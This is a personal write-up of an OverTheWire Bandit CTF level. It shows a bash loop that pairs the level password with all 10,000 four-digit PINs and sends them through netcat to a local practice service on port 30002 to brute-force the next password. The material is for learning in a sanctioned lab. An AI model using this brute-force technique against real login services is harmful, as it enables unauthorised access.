# Bandit Level 24 → Level 25

## Level Goal

Retrieve the next level's password by brute-forcing a secret 4-digit PIN using the Bandit24 password.

## Commands Used

```bash
which nc
for i in $(seq -w 0 9999); do echo "$i"; done
read -s -p "Enter Bandit24 password: " PASS
echo
for i in $(seq -w 0 9999); do
  echo "$PASS $i"
done > /tmp/pins.txt
unset PASS
wc -l /tmp/pins.txt
nc localhost 30002 < /tmp/pins.txt
```

## Approach

1. Connected to Bandit24.
2. Checked the availability of Netcat.
3. Generated all 10,000 possible 4-digit PIN combinations.
4. Combined each PIN with the Bandit24 password.
5. Stored the combinations in `/tmp/pins.txt`.
6. Verified that the file contained 10,000 lines.
7. Used Netcat to send all combinations through a single connection to port 30002.
8. Retrieved the next level's password.
9. Successfully logged in to Bandit25.

## What I Learned

- Bash `for` loops.
- Generating number sequences using `seq`.
- Brute-force password testing in a controlled CTF environment.
- Using Netcat (`nc`) for network communication.
- Input redirection using `<`.
- Output redirection using `>`.
- Automating repetitive tasks using shell scripting.

## Key Takeaway

Brute-force testing can automate attempts across a defined keyspace. Bash loops and Netcat can work together to test combinations efficiently over a network connection.

## Status

Completed
